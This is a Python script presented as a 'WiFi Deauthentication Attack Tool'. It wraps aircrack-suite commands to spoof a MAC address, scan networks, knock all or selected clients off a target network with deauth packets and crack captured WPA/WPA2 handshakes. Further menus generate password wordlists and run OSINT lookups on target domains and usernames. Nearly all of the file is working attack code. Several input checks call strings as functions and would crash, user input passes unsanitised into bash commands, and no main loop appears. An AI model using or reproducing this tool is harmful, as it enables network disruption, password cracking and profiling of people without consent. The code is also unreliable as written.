import subprocess
import time
from colorama import init, Fore, Style
import shutil

init(autoreset=True)


#-------------------general functions-------------------#
def othercmd(command):
    subprocess.Popen([
        "xterm",
        "-hold",
        "-e",
        "bash",
        "-c",
        f"{command}; exec bash"
    ])

def check_root():
    if not shutil.which("sudo"):
        print(Fore.RED + Style.BRIGHT + "\n[!] 'sudo' is not installed. Please install it and run the script again.\n")
        exit(1)
    if subprocess.run(["sudo", "-n", "true"]).returncode != 0:
        print(Fore.RED + Style.BRIGHT + "\n[!] This script requires root privileges. Please run it with 'sudo'.\n")
        exit(1)

def check_dependencies():
    tools=["airmon-ng", "airodump-ng", "aireplay-ng", "macchanger","aircrack-ng", "cupp", "crunch", "cewl", "theHarvester", "sherlock", "exiftool"]
    toolsmissing=[]
    for tool in tools:
        time.sleep(0.2)
        if shutil.which(tool):
            print(Fore.GREEN + Style.DIM + f"[+] {tool} is installed.")
        if not shutil.which(tool):
            print(Fore.RED + Style.DIM + f"[-] {tool} is NOT installed.")
            toolsmissing.append(tool)
    for i in toolsmissing:
        print(Fore.YELLOW + Style.BRIGHT + f"\n[!] Installing missing tool: {i}\n")
        time.sleep(1)
        subprocess.run(["apt-get", "install", "-y", i])

def bannerprint():
    print(Fore.GREEN + "  ██████╗ ██╗  ██╗██████╗ ██╗  ██╗██████╗ ██╗████████╗")
    print(Fore.GREEN + " ██╔═████╗╚██╗██╔╝██╔══██╗██║ ██╔╝██╔══██╗██║╚══██╔══╝")
    print(Fore.GREEN + " ██║██╔██║ ╚███╔╝ ██║  ██║█████╔╝ ██████╔╝██║   ██║")
    print(Fore.GREEN + " ████╔╝██║ ██╔██╗ ██║  ██║██╔═██╗ ██╔══██╗██║   ██║")
    print(Fore.GREEN + " ╚██████╔╝██╔╝ ██╗██████╔╝██║  ██╗██████╔╝██║   ██║")
    print(Fore.GREEN + "  ╚═════╝ ╚═╝  ╚═╝╚═════╝ ╚═╝  ╚═╝╚═════╝ ╚═╝   ╚═╝")
    print(Fore.CYAN + "      Created by 0xd4rkBIT")
    print(Fore.CYAN + "      \nWiFi Deauthentication Attack Tool")

#--------------------Menu--------------------------------#
def main_menu():
    subprocess.run(["clear"])
    bannerprint()
    print(Fore.GREEN + Style.BRIGHT + "\nMENU:")
    print(Fore.CYAN  + "1. Wireless hacking")
    print(Fore.CYAN  + "2. Wordlist generation")
    print(Fore.CYAN  + "3. OSINT tools\n")
    print(Fore.YELLOW + "Select an option (1-3): or 'ctrl - c' to quit: ", end="")
    choice=input(Fore.GREEN + "\nChoice: ")
    return choice

def wordlist_menu():
    subprocess.run(["clear"])
    bannerprint()
    print(Fore.GREEN + Style.BRIGHT + "\nMENU:")
    print(Fore.CYAN  + "1. Generate wordlist using Crunch")
    print(Fore.CYAN  + "2. Generate wordlist using CUPP")
    print(Fore.CYAN  + "3. Generate wordlist using Cewl")
    print(Fore.CYAN  + "4. Back to Main Menu\n")
    print(Fore.YELLOW + "Select an option (1-4): or 'ctrl - c' to quit: ", end="")
    choice=input(Fore.GREEN + "\nChoice: ")
    return choice

def wireless_menu():
    subprocess.run(["clear"])
    bannerprint()
    print(Fore.GREEN + Style.BRIGHT + "\nMENU:")
    print(Fore.CYAN  + "1. Wlan0mon ON")
    print(Fore.CYAN  + "2. Scan for WiFi Networks")
    print(Fore.GREEN  +  "------------deauth------------")
    print(Fore.CYAN  + "3. Kick all clients from Targeted Network")
    print(Fore.CYAN  + "4. Attack some specific client from Targeted Network")
    print(Fore.GREEN  +  "------------deauth------------")
    print(Fore.CYAN  + "5. Crack WPA/WPA2 Handshake")
    print(Fore.CYAN  + "6. Wlan0mon OFF\n")
    print(Fore.CYAN  + "7. Back to Main Menu\n")
    print(Fore.YELLOW + "Select an option (1-7) or 'ctrl - c' to quit: ", end="")
    choice=input(Fore.GREEN + "\nChoice: ")
    return choice

def osint_menu():
    subprocess.run(["clear"])
    bannerprint()
    print(Fore.GREEN + Style.BRIGHT + "\nOSINT MENU:")
    print(Fore.CYAN  + "1. TheHarvester")
    print(Fore.CYAN  + "2. Sherlock")
    print(Fore.CYAN  + "3. exiftool")
    print(Fore.CYAN  + "4. Back to Main Menu\n")
    print(Fore.YELLOW + "Select an option (1-4): or 'ctrl - c' to quit: ", end="")
    choice=input(Fore.GREEN + "\nChoice: ")
    return choice
#-------------------wireless functions-------------------#
def wlan0mon_on():
    cmds = [
        ["airmon-ng", "check", "kill"],                    # Kill conflicting processes
        ["ip", "link", "set", "wlan0", "down"],            # Down interface
        ["macchanger", "-r", "wlan0"],                     # RANDOM MAC SPOOF
        ["ip", "link", "set", "wlan0", "up"],              # Up interface
        ["airmon-ng", "start", "wlan0"],                   # Monitor mode
        ["pkill", "dhclient", "dhcpcd", "wpa_supplicant"]  # Kill DHCP leaks
    ]
    for cmd in cmds:
        subprocess.run(cmd, check=False)

def wlan0mon_off():
    cmds = [
        ["pkill", "-f", "aireplay-ng"],
        ["pkill", "-f", "airodump-ng"],
        ["airmon-ng", "stop", "wlan0mon"],
        ["ip", "link", "set", "wlan0", "down"],
        ["ip", "link", "set", "wlan0", "up"],
        ["systemctl", "restart", "NetworkManager"],
    ]
    for cmd in cmds:
        subprocess.run(cmd, check=False)

def airodump_all(timeout):
    indexnumber=1
    allwifis = []
    process = subprocess.Popen(["airodump-ng", "wlan0mon", "-w", "firstcapture"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(timeout)
    process.terminate()
    with open("firstcapture-01.csv", encoding="utf-8", errors="ignore") as f:
        lines = f.read().splitlines()
        print("Available WiFi networks:")
        print("BSSID\t\tChannel\tESSID")
        print("-" * 50)
        for line in lines[2:]:  
            if line.strip():
                fields = line.split(',')
                if len(fields) > 13:
                    bssid = fields[0].strip()
                    channel = fields[3].strip()
                    essid = fields[13].strip()
                    if essid:  
                        print(f"{indexnumber}\t{bssid}\t{channel}\t{essid}")
                        indexnumber += 1
                        allwifis.append((bssid, channel, essid))
    return allwifis

def getstationsfromcsv():
    stationsaddressall=[]
    with open("capture-01.csv", encoding="utf-8", errors="ignore") as f:
        lines = f.read().splitlines()

    record = False
    for line in lines:
        if "Station MAC" in line:
            record = True
            continue

        if record and line.strip() and len(line.split(',')) > 1:
            mac = line.split(",")[0].strip()
            if len(mac) == 17 and mac.count(":") == 5:
                if mac not in stationsaddressall:
                    stationsaddressall.append(mac)            
    return stationsaddressall  

def airodump_target(bssid, channel):
    othercmd(f"airodump-ng --bssid {bssid} -c {channel} wlan0mon -w capture")

def deauth_attacktarget(bssid, stationmac, number):
    othercmd(f"aireplay-ng -0 {number} -a {bssid} -c {stationmac} wlan0mon")

def crack_wpa(handshakefile, wordlistfile):
    othercmd(f"aircrack-ng -w {wordlistfile} {handshakefile}")

#-------------------wordlist functions-------------------#
def crunch_wordlist():
    min_length=int(input(Fore.YELLOW + "Enter minimum length of the wordlist: "))
    max_length=int(input(Fore.YELLOW + "Enter maximum length of the wordlist: "))
    charset=input(Fore.YELLOW + "Enter character set (e.g., abc123!@#): ")
    outputfile=input(Fore.YELLOW + "Enter output file name (e.g., wordlist.txt): ")
    if not outputfile():
        outputfile="wordlist.txt"
    othercmd(f"crunch {min_length} {max_length} {charset} -o {outputfile}")
    
def cupp_wordlist():
    othercmd("cupp -i")

def cewl_wordlist():
    url=input(Fore.YELLOW + "Enter the URL to scrape words from: ")
    depth=int(input(Fore.YELLOW + "Enter the depth of the crawl (e.g., 2): "))
    outputfile=input(Fore.YELLOW + "Enter output file name (e.g., cewl_wordlist.txt): ")
    if not outputfile():
        outputfile="wordlist.txt"
    othercmd(f"cewl -d {depth} -w {outputfile} {url}")

#-------------------osint functions-------------------#
def theharvester_osint():
    target=input(Fore.YELLOW + "Enter the target domain or email")  
    sources=input(Fore.YELLOW + "Enter sources (e.g., google,bing,yahoo): ")
    filetosave=input(Fore.YELLOW + "Enter output file name (e.g., harvester_output.txt): ")
    if not sources():
        sources="all"
    if not filetosave():
        othercmd(f"theHarvester -d {target} -b {sources}")
    else:
        othercmd(f"theHarvester -d {target} -b {sources} -f {filetosave}")

def sherlock_osint():
    target=input(Fore.YELLOW + "Enter the target username: ")
    othercmd(f"sherlock {target}")

def exiftool_osint():
    fileinput=input(Fore.YELLOW + "Enter the file path to analyze: ")
    othercmd(f"exiftool {fileinput}")